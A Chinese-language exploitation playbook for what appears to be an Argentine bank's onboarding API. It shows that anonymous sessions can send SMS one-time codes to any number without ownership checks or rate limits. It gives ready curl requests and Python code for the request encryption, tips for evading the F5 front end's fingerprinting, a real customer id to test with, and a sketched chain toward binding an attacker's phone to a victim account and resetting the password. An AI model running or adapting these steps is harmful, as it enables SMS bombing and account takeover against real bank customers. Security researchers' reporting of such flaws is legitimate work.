# 数字开户 onboarding BFF：匿名 OTP 下发接口不校验会话/号码归属

## 结论
`POST /onboarding/api/v1.0/claves/sms/generacion`

- 只需要一个**匿名可免费领取的 session-id**（无 Cookie / Authorization）
- body 只需一个 AES 信封格式的 `numero`
- **不校验「该号码是否属于请求指定的人（id_persona）」**：带自控 / 合成 / 真实客户 / 不存在 的 id，
  甚至完全不传 `X-Id-Persona`，一律放行
- 每次调用都返回**新的** `identificador`，连续发送不出现 429

⇒ 直接的短信轰炸原语。
⇒ 更深一层：校验接口把 `numero/identificador/token` 三元组原样转发给内部 token 服务，
三元组里**没有任何 persona 字段** ⇒「手机号验证」与「被验证的人」之间没有绑定，
攻击者可让系统把任意（攻击者可控）号码记为通过验证的客户联系电话。
本环境无阿根廷接码号，未完成「写入受害客户联系电话 → 改密」的最后一环。

## 前置条件
1. 目标公网可达，无需任何账号 / Cookie / Authorization / 验证码。
2. 匿名可读 `/onboarding/assets/environment-specific-settings/settings.json` 取 `leds`；
   信封算法：`key = SHA-256(leds)`，`信封 = IV(32 位 hex) + base64(AES-256-CBC-PKCS7(明文))`。
3. `curl` 必须 `--noproxy '*'`；前置 F5 会按 TLS 指纹重置 python/urllib，**发请求只用 curl**，
   Python 只做本地加解密。限速 ≥3s/请求。
4. 号码 / 文档需合阿根廷格式（8 位 DNI、10 位手机号）。

## 步骤 0 — 取口令与造信封
```bash
curl -sS --noproxy '*' \
  "https://<HOST>/onboarding/assets/environment-specific-settings/settings.json"
# → 200 JSON，取 leds
```
```python
# env.py
import os, hashlib, base64
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
def enc(plain: str, leds: str) -> str:
    key = hashlib.sha256(leds.encode()).digest()
    iv = os.urandom(16)
    pad = 16 - len(plain.encode()) % 16
    data = plain.encode() + bytes([pad]) * pad
    e = Cipher(algorithms.AES(key), modes.CBC(iv)).encryptor()
    return iv.hex() + base64.b64encode(e.update(data) + e.finalize()).decode()
```

## 步骤 1 — 匿名免费建会话（真实后端会话，无需注册）
```bash
curl -sS --noproxy '*' -X POST \
  "https://<HOST>/onboarding/api/v1.0/consulta-oferta?canal=autogestion&deal=9999" \
  -H 'Content-Type: application/json' \
  -H "session-id: $(uuidgen)" \
  --data-binary '{"numero_documento":"<enc(8位DNI)>","email":"<enc(a@b.invalid)>","telefono":{"numero":"<enc(10位号码)>"}}'
# → 200 {"id_persona":"<enc>","id_session":...}
# 解密 id_persona 即为服务端绑定到该会话的内部客户号
```

## 步骤 2 — 核心：匿名下发 OTP
```bash
curl -sS --noproxy '*' -X POST \
  "https://<HOST>/onboarding/api/v1.0/claves/sms/generacion" \
  -H 'Content-Type: application/json' \
  -H "session-id: <上一步的会话>" \
  --data-binary '{"numero":"<enc(1100000000)>"}'
# → 200 116B {"identificador":"<信封>"}，解密 = UUID
```
**注意：不传 `X-Id-Persona` 同样返回 200**，说明下发动作与「人」无关。

## 步骤 3 — 证明归属旁路 + 轰炸
同一条请求，把 `X-Id-Persona` 依次替换为：

| X-Id-Persona | 结果 |
|---|---|
| 本会话自己的 id | 200，新 identificador |
| 合成 / 不存在的 id（如 990000123） | 200，新 identificador |
| 真实客户 id（如 13007904） | 200，新 identificador |
| 完全不带头 | 200，新 identificador |

连续发送不出现 429 / 人机校验 ⇒ 无频控，可对任意号码轰炸。

## 步骤 4 — 校验接口的字段要求与下游泄露
```bash
curl -sS --noproxy '*' -X POST \
  "https://<HOST>/onboarding/api/v1.0/claves/sms/validacion" \
  -H 'Content-Type: application/json' \
  -H "session-id: <会话>" -H "X-Id-Persona: <任意 id>" \
  --data-binary '{"numero":"<enc>","identificador":"<enc(UUID)>","token":"<enc(000000)>"}'
# → 422 {"detalle":"ExternalApiException ejecutando 'POST https://<内网API主机>/…/api-notificaciones/v1.0/token/validacion'",
#        "errores":[{"detalle":"El token es invalido"}]}
```
- 三字段都必须 AES 信封（token 传明文 → 500 `StringIndexOutOfBoundsException (begin 32, end 6, length 6)`，
  说明前 32 字符被当作 IV 解析）。
- 回显泄露内网 API 主机名与下游服务路径（Feign 未捕获异常）。
- 下游校验入参只有 `numero/identificador/token`，**无 persona** ⇒ 号码验证结果无法归属到具体客户。

## 步骤 5 — 旁证：查询接口无 persona 维度
`/onboarding/api/v1.0/claves/sms/busqueda` 对 5 种 `X-Id-Persona` × 4 个号码
一律返回 `{"ya_validado":false}`，无报错、无 persona 维度。

## 判据汇总
| 现象 | 含义 |
|---|---|
| 200 + 新的 `identificador`（解密为 UUID） | OTP 下发成功（载体成立） |
| 换任意 `X-Id-Persona`，乃至不带头仍 200 | **无归属校验**（本漏洞核心） |
| 连续多发给 200 | 无频控 → 短信轰炸 |
| 422 且回显内网 `…/token/validacion` | 校验委托内部服务，三元组无 persona → 号码绑定旁路 |
| token 明文 → 500 StringIndexOutOfBounds(32,6) | 字段必须是 IV(32hex)+base64 信封 |

## 失败常见原因
1. 走代理或直接用 python/urllib3 发包 → 拿到代理页 / 被 F5 按 TLS 指纹重置，造成假 200/假 500。
2. 信封格式不对：IV 必须是 32 位 hex 且随密文一起提交；padding 必须 PKCS7。
3. 号码 / DNI 不是阿根廷格式，业务层先拒。
4. 限速过密 → 前置拦截，误判为「有频控」。
5. 把「下发成功」直接当成「号码已验证」：必须看下游校验三元组是否含 persona，才判断归属绑定是否成立。

## 同类条目（不同系统，别混用）
- OBI 客户门户 `/obi/usuarios/api/claves/sms`（personas 主机，RSA-OAEP 信封）同样可匿名对任意
  id_persona + 任意号码发码，属另一套 BFF，端点/信封都不同。
- 本条目是**数字开户 onboarding BFF**（`/onboarding/api/v1.0/`，AES 信封 + session-id 头）。